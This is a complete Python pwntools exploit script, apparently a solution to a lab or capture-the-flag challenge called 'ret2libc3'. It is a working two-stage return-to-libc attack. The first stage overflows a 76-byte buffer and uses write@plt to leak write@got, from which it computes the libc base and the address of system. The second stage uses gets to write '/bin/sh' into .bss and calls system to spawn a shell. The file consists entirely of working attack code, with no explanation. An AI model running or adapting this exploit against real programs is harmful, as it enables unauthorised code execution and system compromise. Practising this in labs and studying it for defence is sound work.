#!/usr/bin/env python3
"""ret2libc3: leak write@got with write@plt, then ret2libc second stage."""

from pwn import ELF, p32, u32
from common import LIBC32, ROOT, prove, start

e, p = start("ret2libc3")
libc = ELF(str(LIBC32), checksec=False)
bss = e.bss()

stage1 = b"A" * 76
stage1 += p32(e.plt["write"]) + p32(e.symbols["main"])
stage1 += p32(1) + p32(e.got["write"]) + p32(4)
p.sendline(stage1)
leak = p.recvn(4, timeout=3)
libc_base = u32(leak) - libc.symbols["write"]
system = libc_base + libc.symbols["system"]
print(f"[*] write leak = {leak.hex()}  libc_base = {libc_base:#x}  system = {system:#x}")

pop_ebx = 0x0804901E            # pop ebx ; ret (from _init)
stage2 = b"A" * 76
stage2 += p32(e.plt["gets"]) + p32(pop_ebx) + p32(bss)
stage2 += p32(system) + p32(0xDEADBEEF) + p32(bss)
p.sendline(stage2)
p.sendline(b"/bin/sh")
prove(p)
